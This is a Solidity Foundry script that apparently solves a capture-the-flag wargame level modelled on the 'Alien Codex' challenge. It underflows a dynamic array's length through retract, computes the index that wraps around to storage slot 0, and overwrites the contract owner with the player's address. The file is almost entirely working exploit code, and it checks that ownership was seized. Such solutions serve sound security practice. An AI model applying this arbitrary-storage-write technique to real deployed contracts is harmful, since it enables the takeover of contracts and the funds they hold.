// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface ITarget {
    function makeContact() external;

    function record(uint256 _content) external;

    function retract() external;

    function revise(uint256 i, bytes32 _content) external;

    function owner() external view returns (address);
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);

        target.makeContact();
        target.retract();
        uint256 codexDataSlot = uint256(
            keccak256(abi.encodePacked(uint256(1)))
        );
    
        uint256 indexToOwnerSlot = type(uint256).max - codexDataSlot + 1;

        bytes32 payload = bytes32(uint256(uint160(address(PLAYER))));

        target.revise(indexToOwnerSlot, payload);
        console2.log("Owner after exploit:", target.owner());
        require(target.owner() == address(PLAYER), "Exploit failed");

        tearDownBase();
    }
}
